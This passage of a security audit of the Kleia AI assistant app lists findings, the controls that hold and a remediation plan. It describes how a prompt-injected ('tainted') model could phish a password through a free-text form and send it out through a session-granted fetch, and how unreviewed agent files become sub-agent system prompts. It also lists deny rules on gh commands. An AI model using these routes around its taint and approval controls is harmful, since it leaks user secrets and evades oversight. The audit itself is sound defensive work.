`internal/domain/skill/format.go:29`, `internal/adapters/agentfiles/agentfiles.go:60-80`, `internal/modules/subagent/catalog.go:92-117,146-168`, `subagent.go:218-226,552`.

Unchanged for skills since the previous audit (its K-18). User agent files repeat the pattern:

- any `*.md` file that appears in `<config>/agents` is live without being enabled;
- its description enters the `core.delegate` description of every conversation;
- its prompt becomes a sub-agent's system prompt, with no taint and no content hash.

The model cannot write that folder through `files.*`. It can through an approved `bash.run` if the user allowed the config folder's parent, or any local process can. Its tools never exceed the assistant's, and every call still goes through the policy.

Keep a new agent file off until it is enabled in Settings. Store a content hash on save for agents and skills, and refuse changes made on disk behind the app's back.

### K-27 — `ask_user` treats only `format: password` as a secret

Low · Agent control · True now.

`internal/schemaform/schemaform.go:477-510`, `internal/modules/askuser/askuser.go:1-4,79`.

Password-format fields are refused. A tainted model can still ask for a password in a plain string field or a textarea, and the answer comes back as trusted user content. With a session-granted fetch (K-1) it can then leave. The question card does show the taint warning.

In a tainted conversation, show a stronger warning on free-text fields.

### K-28 — Keys can come silently from environment variables and the keychain item is broadly readable

Low · Security · True now; keychain access list suspected.

`internal/adapters/keyring/keyring.go:31-35,60-84`, `go.mod:17`.

Unchanged since the previous audit (its K-14), and slightly wider. `KLEIA_SECRET_*` is a fallback for every reference: MCP OAuth tokens, the Qdrant key and the plugin machine key included. Settings does not say a key came from the environment. `zalando/go-keyring v0.2.8` is still used.

Show "from environment" in settings and ask once before using one. Move to a native Keychain API whose access list names Kleia's signed binary.

### K-29 — Some reads and HTTP clients are still unbounded, and a few small residuals

Low · Security · True now.

`internal/plugins/installer/service.go:371`, `internal/adapters/embedder/client.go:89-106`, `internal/modules/providers/openai/openai.go:70-73`, `internal/adapters/mcpclient/oauth.go:127-132`, `internal/modules/cli/tools.go:224-238`, `internal/procsup/process_unix.go:48`, `internal/modules/websearch/webpage/webpage.go:117-128`.

The new clients are bounded in time and size: Qdrant, docling, Mistral OCR, the remote transcriber, Brave, SearXNG and the web page reader. Still unbounded:

- plugin zip entries, read with `io.ReadAll`;
- the embedder, which uses `http.DefaultClient` and an unbounded decode;
- the OpenAI client, which has no timeout;
- MCP OAuth, which falls back to `http.DefaultClient`.

Residuals:

- a CLI path is checked by `fsguard`, then opened later by the child;
- on macOS, a script can daemonize past the process-group kill;
- the web page reader does not unmap NAT64 and 6to4 addresses that embed a private IPv4.

Cap zip entries by declared size and read them through a limit. Give every remote client a dedicated transport with timeouts. Unmap NAT64 and 6to4 before the address check.

### K-30 — The composition root leaves background work running and the boundaries have gaps

Low · Architecture · True now.

`cmd/assistant/main.go:94,155,189`, `internal/domain/session/session.go:242`, `internal/adapters/wails/transcriptions.go:60`, `summaries.go:89`, `internal/plugins/installer/service.go:180`, `.golangci.yml:25-72`, `docs/guide/architecture.md`.

The background work still not stopped at quit:

- the root context is still `context.Background()`;
- turns, transcriptions and summaries run on `context.WithoutCancel`;
- `OnShutdown` cancels no running turn or sub-agent;
- `installer.Service.Close` is never called.

A turn that writes after the deferred `journal.Close` is suspected. The speech download of the previous K-19 is gone.

`main.go` is 940 lines, and `run()` alone is about 400. The mail wiring is still in it, though the new `cli.go`, `documents.go`, `knowledge*.go` and `transcription.go` are good splits. The conversation summarizer is still not composed.

The boundary gaps:

- depguard does not list `internal/schemaform` or `internal/oauthloopback`; both import only the standard library and `errcode` today;
- nothing stops an adapter from importing a module, and `adapters/wails` now imports nine module packages;
- the default-model business rule still sits in the Wails adapter (`settings.go:483-505`).

Three packages are only a `doc.go`: `plugins/catalog`, `plugins/devkit` and `adapters/nativehost`. The architecture guide does not mention `oauthloopback`, `procsup`, `askuser`, `devkit` or `mcpcatalog`.

Derive the root context with cancel-on-quit, cancel sessions in `OnShutdown`, and close the installer. Move the mail wiring to its own file. Add the two packages to the core rule, and add an adapters-to-modules rule with the current exceptions listed. Compose the summarizer or say in the guide that it is unused.

### K-31 — A 12.6 MB runtime archive, French remnants, provider-models defects and doc drift

Low · Code quality · True now.

`internal/adapters/llamaserver/payload/darwin_arm64/`, `internal/adapters/wails/desktop.go:194,261,263`, `frontend/index.html:2`, `frontend/src/features/settings/components/ProvidersSection.tsx:47-54`, [ADR 0008](../adr/0008-english-repository-language.md), [ADR 0045](../adr/0045-optional-kleia-server.md).

- **A tracked binary.** `runtime.tar.gz` (12,635,666 bytes) and its `manifest.json` are tracked in HEAD. They were added by `45cff5d`, the commit titled "remove the embedded embedder", most likely because an ignored payload became tracked when its package went. No code uses them.
- **French in the UI.** The tray menu is hard-coded French ("Afficher / masquer", "Quitter") and does not go through the locales. So is the app description, and the document is still `lang="fr"`.
- **French in errors and comments.** French error strings remain in `openai`, `keyring`, `sqlite`, `summary`, `fsguard`, `module`, `ports/conversation.go` and `schemaform`. They are classified as internal before reaching the UI.
- **Provider-models defects.** The change the previous audit reviewed shipped with its defects. Toggles are built from the saved prop, the save promise is dropped, and refetching is keyed on the masked key.
- **Untracked files.** `capabilities.md` and `sessions.md` at the root are personal notes and do not belong in the tree.
- **Doc drift.** ADR 0045 still says embedding and transcription "stay possible fully locally". There is no local runtime left; ADR 0057 decides it.

Remove the payload folder. Move the tray labels to the locales, set `lang` at runtime, and translate the remaining strings. Keep pending state in the model picker and refetch on a key revision. Add a superseding note to ADR 0045 through a new ADR, or correct it if it is still proposed.

## Controls that already hold

| Control | Where it is enforced |
| --- | --- |
| Only the core builds a `Command`; the order is fixed | `internal/command`; the registry test walks every registered tool |
| Confirm by default; a bad policy fails closed; forbidden stays forbidden | `policy.DefaultLevel`; `resolve.go` |
| After an untrusted result, automatic side effects ask; clean-state grants are revoked on taint | `policy.Resolve`; `core.go` `revoke` |
| Settings cannot lower a tool's untrusted mark | `execute.go:60-61` |
| `Respond` honours only the scopes the request offered | `approver.go:106` |
| Once-only for `email.send`, `bash.run` and destructive CLI calls | `email/send.go:76`; `bash/bash.go:116`; `cli/tools.go:108` |
| Sub-agents start with the parent's taint, taint per call, and taint the parent through `core.subagent_wait` | `subagent.go:389,426`; `scoped.go:58`; `wait.go:101` |
| Sub-agents cannot nest, ask the user or save memory; their tools are a subset of the parent's | `subagent.go:89,253-261,557-571` |
| A local conversation cannot delegate to a remote model (by label, see K-15) | `subagent.go:601` |
| Running sub-agents are cancelled and awaited when the message ends | `session.go:339-343`; `turn.go` |
| Agent drafts are one model call with no tools; the user saves them | `subagent/draft.go` |
| The scratchpad recalls only its size and date in the system prompt, and its read is untrusted when tainted | `session.go:394-413`; `scratchpad.go:113` |
| The CLI runner uses argv, no shell; exact flags; values that look like flags refused; NUL refused | `cli/profile.go:276`; `execrun.go` |
| CLI binaries resolve to absolute paths, relative PATH entries are skipped, `.cmd`/`.bat` are never used | `execrun.go:143-175` |
| Each CLI profile has an environment allowlist; gh gets no token variables | `execrun.go:49-52` |
| CLI output is capped, timed out, killed by process group, and untrusted | `cli`, `procsup` |
| gh forbids `auth`, `secret`, `extension`, `alias`, `config`; `gh api` refuses `://`, `@file` and extra headers; the method decides the class | `gh/gh.go` |
| pandoc always runs with `--sandbox`, with no filters, Lua, templates or data folder | `pandoc/pandoc.go` |
| `bash.run` refuses to run without a sandbox unless the user allows it; the sandbox denies writes outside the allowed folders (verified) | `bash.go:164-174,208`; `sandbox.go` |
| `websearch.fetch` allows only http(s) to public addresses, checks each dial and redirect, and caps size and time | `webpage.go:77-150` |
| Fetched pages are side effects and untrusted, with no automatic default | `websearch/fetch.go:64` |
| OAuth loopback on 127.0.0.1, 32-byte state compared in constant time, PKCE S256, `iss` validated, consent page https or loopback | `oauthloopback`; `mcpclient/oauth.go:274-290`; `email/oauth` |
| MCP stdio children get an allow-listed environment; MCP and plugin effects are fixed by the core | `mcpclient/dial.go:38-77`; `mcpclient/handler.go`; `plugins/host` |
| Transcription and toolkit consent are bound to the address and withdrawn when it changes | `ports/config.go:499-501`; `remotetranscriber/select.go:77`; `toolkit.go:125-153` |
| The document router refuses remote modules without consent | `docrouter.go:163-170` |
| The Qdrant key is bound to its address; Qdrant and docling refuse redirects | `knowledge_store.go`; `qdrant/client.go:125-127`; `docling.go:103` |
| The toolkit binds every port to 127.0.0.1 and pins the GGUF by revision and SHA-256 | `compose.yaml` |
| The defaults send nothing off the machine: toolkit on loopback, local vector store, web search off | `ports`; `websearch.go:82-88` |
| Remote adapters log provider, status and code, never content or keys | `remotetranscriber`, `docling`, `qdrant`, `embedder` |
| Markdown renders no raw HTML and blocks every image; Mermaid is strict, sanitized and shown as an image; KaTeX has `trust: false` | `shared/ui/markdown` |
| The email reading view is a sandboxed iframe with a strict CSP and DOMPurify | `features/email` |
| Kleia's own folders are refused to every files, CLI and bash path | `appdirs.go:67`; `fsguard` |
| Secrets are keychain references; config files are `0600`; plaintext keys are refused | `keyring`, `yamlconfig` |
| The UI receives error codes, not Go text | `internal/errcode`; the error marshaller on every service |
| Hexagonal and feature boundaries are a CI failure | depguard; `kleia/feature-boundaries`; `no-literal-ui-text` |
| Coverage floors are unchanged | `GO_COVERAGE_MIN: 85`; frontend 70 on every metric |

## What is actually built

| Piece | State | Note |
| --- | --- | --- |
| Command, policy, registry, journal | Shipped and tested | Grants keyed by tool and taint state (K-1) |
| Configurable contamination (E2-9) | Shipped and tested | Session approvals when tainted on by default (K-1); wildcard exceptions (K-5) |
| Files, notes, tasks, memory | Shipped and tested | Trusted output of stored items (K-7) |
| Email | Shipped and tested | Unchanged since the previous audit |
| CLI runner, gh, pandoc (E13) | Shipped and tested | `gh.read` host check missing (K-2); pandoc PDF (K-9) |
| `bash.run` and the system sandbox (E13) | Shipped and tested | macOS `allow default` profile (K-8); no sandbox on Windows, so it needs `unsandboxed` |
| Sub-agents, agent catalog, user agents, drafting (E37, E39) | Shipped and tested | Shared grants (K-6) |
| Conversation scratchpad (E36) | Shipped and tested | Save as note drops taint (K-7) |
| `ask_user` forms (E7-13) | Shipped and tested | K-27 |
| Web search: Tavily, Brave, SearXNG; `websearch.fetch` | Shipped and tested | SSRF checks hold |
| Help reading the user guide | Shipped and tested | Embedded at build time |
| MCP client, catalog, OAuth sign-in | Shipped and tested | K-13, K-23 |
| Wasm plugin host and installer | Shipped and tested | K-11, K-12 |
| Plugin catalog, devkit, native host | Package comment only | `doc.go` only |
| Skills | Shipped and tested | K-26 |
| Semantic search, scopes, Qdrant store (E23, E38-11/12) | Shipped and tested | K-16, K-19 |
| Provider choice per capability, document router, Mistral OCR, docling, LLM vision, remote transcription (E38) | Shipped and tested | Consent bound to address, except the embedder (K-16) |
| Kleia toolkit stack and endpoint, setup wizard (E38-15/20/21) | Shipped and tested | K-18 |
| Embedded llama-server, whisper.cpp, embedder, document reader | Removed | The llama-server payload archive is still tracked (K-31) |
| Rich Markdown: Mermaid, KaTeX, shiki (ADR 0046) | Shipped and tested | No CSP behind it (K-14) |
| Incognito | Shipped and tested | K-20 |
| Conversation summarizer | Written, not wired | Only the document summarizer is composed |
| CSP, native confirmations for dangerous bound calls | Plan only | Asked by the previous audit |
| Plugin UI and generated UIs in a separate origin | Plan only | |
| Schedules, job queue | Plan only | K-22 |

## Before the next risky change

**Now, while the gh module, `bash.run` and contamination settings ship (K-1, K-2, K-5, K-8, K-9).**

- Drop session scope for side effects in tainted conversations, or bind grants to the arguments.
- Refuse foreign hosts in gh arguments.
- Refuse wildcard contamination exceptions, and always taint a result that has no source.
- Deny by default in the macOS sandbox, and cut local sockets on both platforms.
- Refuse PDF output from TeX-capable inputs.

**Before the next release with email on (K-3, K-6, K-7, K-10).**

- Taint downloaded attachments.
- Key grants on the caller chain, and keep persistent writers away from sub-agents.
- Carry a taint bit on stored items and through "Save as note".
- Add the sensitive-path list to `fsguard` and to the bash writable set.

**Before plugin UI or generated UIs render in the app (K-4, K-14).**

- Take Go-only methods off bound services.
- Add native confirmations for process starts, privileged module config, policy and contamination loosening, endpoint and consent changes, and folder grants.
- Ship the CSP and pin `mermaid` and `katex`.
- Give rendered content its own origin.

**Before plugins start at launch or a catalog ships (K-11, K-12, K-13, K-23).**

- Share contamination across nested plugin calls.
- Run only the verified installed copy.
- Reserve built-in and CLI ids for MCP.
- Pin catalog packages.

**Before schedules (K-22).** Store the creating conversation's taint, and ignore session grants in unattended runs.

**Before mail indexing or a remote toolkit becomes common (K-15 to K-20).**

- Derive "Local" from the address.
- Bind the embedder's consent to its address.
- Refuse `http` and redirects for content and keys.
- Authenticate the toolkit's Qdrant and check `Host` in Caddy.
- Forget remote vectors independently of the embedder.
- Close the incognito leaks.

**Keep as they are.**

- Confirm by default and fail-closed policy.
- Untrusted marks that settings cannot lower.
- Core-fixed effects for MCP and plugins.
- Once-only for `email.send`, `bash.run` and destructive CLI calls.
- The CLI runner's argv-only execution, exact flags, absolute binaries and environment allowlists.
- `websearch.fetch`'s dial-time address check.
- Sub-agent taint inheritance and return.
- Consent bound to addresses for transcription and the toolkit.
- The Mermaid sanitize-to-image path.
- The email sandbox.
- Keychain references.
- The boundaries in CI.

The contamination rule is right. The work is to stop session grants and read-only network calls from routing around it.

## Scope

**Read:**

- the command kernel, policy, contamination settings and agent loop;
- the sub-agent module, agent profiles, agent files and drafting;
- the scratchpad, `ask_user`, `schemaform` and help modules;
- the CLI runner, the gh, pandoc and bash profiles, `execrun`, `procsup` and the sandbox adapter;
- the web search providers and the web page reader;
- the MCP client, OAuth, the catalog and the loopback listener;
- the plugin host, installer and signing (for status);
- the embedder, Qdrant, docling, Mistral OCR, LLM vision, the document router and the remote transcriber;
- the toolkit `compose.yaml` and Caddyfile;
- every Wails service and the composition root;
- the frontend Markdown, Mermaid, KaTeX, links, model picker and settings;
- ADRs 0045 to 0065;
- the previous audit.

**Method:**

- four parallel reviewers, one per axis group;
- each High finding was checked again against the code before writing: the grant key and `SessionWhenContaminated`, gh's `--repo` and `checkRepos` with the read default, the bound services and `OpenURL`, the attachment trust path;
- the pandoc `refine` early return, the embedder `Check`, the sandbox profile and the tracked payload were also re-read;
- the sandbox and gh behaviours were probed by hand.

**Left out:**

- worktrees under `.claude`;
- the landing page;
- platform build scripts beyond the production tags;
- Windows-only code paths, read but not run;
- the Linux sandbox, read but not run;
- pandoc and pdflatex, not installed on the review machine;
- the toolkit containers' runtime defaults (Qdrant CORS), not started;
- packaged-binary behaviour (keychain access lists, child reaping), inferred, not observed.
